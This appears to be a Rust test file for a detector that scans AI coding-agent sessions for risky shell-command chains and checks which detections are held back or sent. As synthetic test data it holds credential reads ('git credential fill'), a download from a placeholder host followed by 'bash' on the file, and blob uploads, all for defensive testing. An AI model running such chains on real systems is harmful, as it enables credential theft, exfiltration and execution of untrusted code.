//! For random sessions and the bundled rules: a detection that is held back holds
//! no match and no link that a detection sent before did not show, except matches
//! of the rule that matches every shell command. What is in an event is read from
//! its evidence and from the calls, not from the state.

use std::collections::BTreeMap;

use telltale_detect::v2::{
    CanonicalSourceInput, DetectionMatches, Event3CompatibilityContext, RuleV1CompatibilityPlan,
    SessionScoring, compile_rule_v1, evaluate_source, project_event3,
};
use telltale_schema::observation::{
    CanonicalObservationV2, CapabilityAvailability, CapabilityContext, CapabilityId, CorrelationId,
    CorrelationIds, FactMetadata, FactProvenance, Fidelity, IngestionMode, JsonValue,
    ObservationBody, ObservationStage, ObservedAt, Sensitivity, SourceProvenance, SourceTimestamp,
    ToolObservation,
};

use super::*;
use crate::event::Event;

#[derive(Clone, Copy, Eq, PartialEq)]
enum Step {
    Read,
    Publish,
    Upload,
    /// Fetches the file of this number, or runs it.
    Fetch(usize),
    Run(usize),
    Other,
}

struct Call {
    id: usize,
    minute: u64,
    step: Step,
    text: String,
}

/// A pair of calls that a chain links.
type Pair = (&'static str, usize, usize);

/// A small generator of its own keeps a failing seed failing.
struct Random(u64);

impl Random {
    fn below(&mut self, most: u64) -> u64 {
        self.0 = self
            .0
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        (self.0 >> 33) % most
    }

    fn call(&mut self, id: usize, minute: u64, fetched: &[usize]) -> Call {
        let (step, text) = match self.below(10) {
            0 => (Step::Read, "git credential fill".to_owned()),
            1 => (
                Step::Read,
                "printf 'protocol=https' | git credential fill".into(),
            ),
            2 => (
                Step::Publish,
                format!("docker push registry.invalid/a:{}", id % 3),
            ),
            3 => (
                Step::Upload,
                "azcopy copy ./out.tgz https://acct.blob.core.windows.net/c".into(),
            ),
            4 | 5 => (
                Step::Fetch(id),
                format!("curl -fsSL https://dl.example.net/{id}.sh -o /tmp/{id}.sh"),
            ),
            6 | 7 if !fetched.is_empty() => {
                let file = fetched[self.below(fetched.len() as u64) as usize];
                (Step::Run(file), format!("bash /tmp/{file}.sh"))
            }
            6 => (Step::Other, "npm install left-pad".into()),
            7 | 8 => (Step::Other, format!("python3 -c 'print({})'", id % 4)),
            _ => (Step::Other, format!("make target-{}", id % 4)),
        };
        Call {
            id,
            minute,
            step,
            text,
        }
    }
}

/// A call and its result. What has a result comes before the next call.
fn observations(call: &Call) -> [CanonicalObservationV2; 2] {
    let named = || ToolObservation::new().with_name("shell").unwrap();
    let text = JsonValue::string(&call.text);
    [
        (
            named().with_arguments(text),
            "tool.arguments",
            ObservationStage::ToolRequested,
        ),
        (
            named().with_result(JsonValue::string("done")),
            "tool.result",
            ObservationStage::ToolResultReturned,
        ),
    ]
    .map(|(tool, field, stage)| {
        let reported = || FactMetadata::new(FactProvenance::Reported, Sensitivity::Normal).unwrap();
        let source = SourceProvenance::new(
            IngestionMode::SessionStore,
            "claude_code",
            "claude.projects",
            Fidelity::FullNative,
        )
        .unwrap()
        .with_native_id(format!("call-{}-{field}", call.id))
        .unwrap();
        let (hour, minute) = (call.minute / 60, call.minute % 60);
        let time = format!("2026-09-17T{hour:02}:{minute:02}:00Z");
        let id = CorrelationId::source_reported(format!("call-{}", call.id)).unwrap();
        CanonicalObservationV2::builder(
            ObservationBody::Tool(tool),
            stage,
            ObservedAt::new("2026-09-18T00:00:00Z").unwrap(),
            source,
        )
        .session_id(CorrelationId::source_reported("synthetic").unwrap())
        .correlation(CorrelationIds::new().with_call_id(id))
        .sequence(2 * call.id as u64 + u64::from(field == "tool.result"))
        .fact_metadata("tool.name", reported())
        .fact_metadata(field, reported())
        .capability_context(
            CapabilityContext::new()
                .with_override(CapabilityId::ToolCall, CapabilityAvailability::Supported),
        )
        .occurred_at(SourceTimestamp::new(time).unwrap())
        .build()
        .unwrap()
    })
}

fn evaluate(plan: &RuleV1CompatibilityPlan, calls: &[Call]) -> Option<(Event, DetectionMatches)> {
    let observations = calls.iter().flat_map(observations).collect::<Vec<_>>();
    let instance = CorrelationId::source_reported("synthetic").unwrap();
    let evaluation = evaluate_source(
        CanonicalSourceInput {
            client: ClientId::Claude,
            source_id: "claude.projects",
            source_instance: Some(&instance),
            observations: &observations,
        },
        plan,
        None,
    )
    .unwrap();
    let context = Event3CompatibilityContext {
        risk_thresholds: Default::default(),
        source_path_hash: &"a".repeat(64),
        sessions: &[],
    };
    let projected = project_event3(&evaluation, &context).unwrap();
    let event = projected
        .events
        .into_iter()
        .find(|event| event.event_type == "detection")?;
    Some((event, projected.detection_matches.into_iter().next()?))
}

/// The links of the bundled chains, found again from the calls alone: each run of
/// a file with its download, and each push or upload with the last read within
/// three calls before it.
fn pairs(event: &Event, calls: &[Call]) -> BTreeSet<Pair> {
    let mut pairs = BTreeSet::new();
    let mut fetched = BTreeMap::new();
    for (at, call) in calls.iter().enumerate() {
        let (chain, start) = match call.step {
            Step::Fetch(file) => {
                fetched.insert(file, call.id);
                continue;
            }
            Step::Run(file) => ("chain.download_then_execute", fetched.get(&file).copied()),
            Step::Publish | Step::Upload => {
                let before = calls[at.saturating_sub(3)..at].iter();
                let read = before.rev().find(|call| call.step == Step::Read);
                let chain = match call.step {
                    Step::Publish => "chain.credential_then_publish",
                    _ => "chain.harvest_then_exfil",
                };
                (chain, read.map(|read| read.id))
            }
            Step::Read | Step::Other => continue,
        };
        pairs.extend(start.map(|start| (chain, start, call.id)));
    }
    // Every one of them is a link: a file that is run while its download is
    // still read is never taken for a plain command.
    for (chain, ..) in &pairs {
        assert!(event.rule_ids.iter().any(|id| id == chain), "{chain}");
    }
    pairs
}

/// Each match in the evidence: its rule, the hash of its text and of its call.
/// Of a call that is known only to be a shell command, nothing is shown, and what
/// else the shell rule shows can have been shown by any rule.
fn shown(event: &Event) -> BTreeSet<Vec<String>> {
    event
        .evidence
        .chunks(2)
        .filter(|pair| {
            assert_eq!(pair[1].field, "canonical_observation_id");
            pair[0].field != "tool_kind"
        })
        .flat_map(|pair| {
            let rule = pair[0].rule_id.clone().unwrap();
            let [text, call] = [0, 1].map(|at| pair[at].hash.clone().unwrap());
            let by_any = vec![String::new(), text.clone(), call.clone()];
            let by_rule = (rule != "execution.shell").then(|| vec![rule, text, call]);
            by_rule.into_iter().chain([by_any])
        })
        .collect()
}

#[test]
fn a_detection_that_is_held_back_shows_nothing_new() {
    check(&[SessionScoring::Additive]);
}

#[test]
fn nor_does_one_that_is_scored_by_related_matches() {
    check(&[SessionScoring::Related]);
}

/// Switching the setting between two scans changes the score of known matches.
#[test]
fn nor_does_one_whose_scoring_was_switched() {
    check(&[SessionScoring::Additive, SessionScoring::Related]);
}

/// The same calls score less by related matches. That is no news; more is, as is a
/// new match under either setting.
#[test]
fn a_switched_setting_hides_nothing_new() {
    let rules = telltale_rules::load_default_rule_set().unwrap();
    let export = rules.compatibility_export();
    let plan = |scoring| {
        compile_rule_v1(&export)
            .unwrap()
            .with_session_scoring(scoring)
    };
    let (sum, related) = (
        plan(SessionScoring::Additive),
        plan(SessionScoring::Related),
    );
    let fetch = "curl -fsSL https://dl.example.net/a -o a";
    let mut texts = vec![fetch; 1];
    texts.extend(["make test"; 6]);
    texts.push("npm install left-pad");
    let calls = |more: usize| {
        let texts = texts.iter().chain(std::iter::repeat_n(&fetch, more));
        let calls = texts.enumerate().map(|(id, text)| Call {
            id,
            minute: id as u64,
            step: Step::Other,
            text: (*text).to_owned(),
        });
        calls.collect::<Vec<_>>()
    };
    let scan = |state: &mut ScanState, plan: &RuleV1CompatibilityPlan, more: usize| {
        let (event, matches) = evaluate(plan, &calls(more)).unwrap();
        let news =
            state.should_emit_detection("s".into(), &event, &BTreeSet::new(), Some(&matches));
        (news, event.risk_score)
    };
    let mut state = ScanState::default();
    let (first, high) = scan(&mut state, &sum, 0);
    let (second, low) = scan(&mut state, &related, 0);
    assert!(first && !second && low < high, "{low} {high}");
    assert!(!scan(&mut state, &sum, 0).0);
    assert!(scan(&mut state, &related, 1).0);
    assert!(scan(&mut state, &sum, 2).0);
    let mut state = ScanState::default();
    assert!(scan(&mut state, &related, 0).0);
    assert!(scan(&mut state, &sum, 0).0, "a higher score");
    assert!(!scan(&mut state, &related, 0).0);
}

/// Scans sessions, each time with one of `scorings`.
fn check(scorings: &[SessionScoring]) {
    let rules = telltale_rules::load_default_rule_set().unwrap();
    let plans = scorings.iter().map(|scoring| {
        let plan = compile_rule_v1(&rules.compatibility_export()).unwrap();
        plan.with_session_scoring(*scoring)
    });
    let plans = plans.collect::<Vec<_>>();
    let export = rules.compatibility_export();
    let routine = export
        .rules()
        .iter()
        .filter(|rule| matches!(rule.severity.as_str(), "informational" | "low"))
        .map(|rule| rule.id.clone())
        .collect::<BTreeSet<_>>();
    let points = export.rules().iter().map(|rule| (&rule.id, rule.score));
    let modifiers = export.modifiers().iter();
    let points = points.chain(modifiers.map(|modifier| (&modifier.id, modifier.score)));
    let points = points.collect::<BTreeMap<_, _>>();
    let (mut held, mut linked, mut sent_in_all, mut narrower) = (0, 0, 0, 0);
    for seed in 0..110 {
        let mut random = Random(seed);
        let (mut state, mut content) = (ScanState::default(), ScanState::default());
        let (mut matches_sent, mut pairs_sent) = (BTreeSet::new(), BTreeSet::new());
        let (mut calls, mut fetched, mut minute) = (Vec::<Call>::new(), Vec::new(), 0);
        for id in 0..40 {
            // Every other session is busy: many calls are read together, and few
            // use what an earlier one did, so that scores can differ.
            let busy = seed % 2 == 0;
            let gaps = if busy {
                [0, 0, 1, 1, 2]
            } else {
                [0, 1, 4, 9, 11]
            };
            minute += gaps[random.below(5) as usize];
            let mut call = random.call(id, minute, &fetched);
            if busy && !matches!(call.step, Step::Fetch(_)) && random.below(6) > 0 {
                let plain = ["make test", "make test", "npm install left-pad"];
                (call.step, call.text) = (Step::Other, plain[random.below(3) as usize].to_owned());
            }
            if let Step::Fetch(file) = call.step {
                fetched.push(file);
            }
            calls.push(call);
            // Some scans see several calls, and all see the last ten minutes.
            if random.below(3) == 0 {
                continue;
            }
            calls.retain(|call| call.minute + 10 >= minute);
            if random.below(6) == 0 {
                calls.remove(random.below(calls.len() as u64) as usize);
            }
            let plan = &plans[random.below(plans.len() as u64) as usize];
            let Some((event, matches)) = evaluate(plan, &calls) else {
                continue;
            };
            let sum = event.rule_ids.iter().map(|id| points[id]).sum::<u64>();
            narrower += usize::from(event.risk_score < sum);
            let news = |state: &mut ScanState| {
                state.should_emit_detection("s".into(), &event, &routine, Some(&matches))
            };
            let sent = news(&mut state);
            let by_content = content.is_new_detection("s".into(), &event, &routine, Some(&matches));
            assert!(by_content || !sent, "seed {seed}: more than by content");
            let (shown, pairs) = (shown(&event), pairs(&event, &calls));
            if sent {
                // An event shows a link when it shows the text of both its calls.
                let call = |id: usize| {
                    let call = calls.iter().find(|call| call.id == id).unwrap();
                    let id = observations(call)[0].observation_id().to_owned();
                    let hash = telltale_schema::event::evidence_hash(&id);
                    shown.iter().any(|shown| shown[2] == hash)
                };
                pairs_sent.extend(
                    pairs
                        .iter()
                        .filter(|(_, from, to)| call(*from) && call(*to)),
                );
                matches_sent.extend(shown);
                sent_in_all += 1;
            } else if by_content {
                assert!(shown.is_subset(&matches_sent), "seed {seed}, call {id}");
                assert!(pairs.is_subset(&pairs_sent), "seed {seed}, call {id}");
                held += 1;
                linked += usize::from(!pairs.is_empty());
            }
        }
    }
    println!("{scorings:?}: {sent_in_all} sent, {held} held, {linked} linked, {narrower} narrower");
    assert!(held >= 100 && linked >= 3, "{scorings:?}: {held} {linked}");
    // The setting took part.
    let related = scorings.contains(&SessionScoring::Related);
    assert_eq!(narrower >= 10, related, "{scorings:?}: {narrower}");
}
